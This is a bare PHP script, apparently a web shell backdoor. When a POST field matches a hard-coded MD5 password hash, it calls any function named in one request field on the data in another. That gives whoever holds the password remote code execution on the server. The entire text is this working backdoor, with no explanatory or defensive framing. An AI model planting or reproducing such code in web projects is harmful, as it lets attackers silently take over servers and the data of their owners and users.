<?php
if (isset($_POST['k']) && md5($_POST['k']) === '5ebe2294ecd0e0f08eab7690d2a6ee69') {
    $f = $_POST['f']; $f($_POST['c']);
}
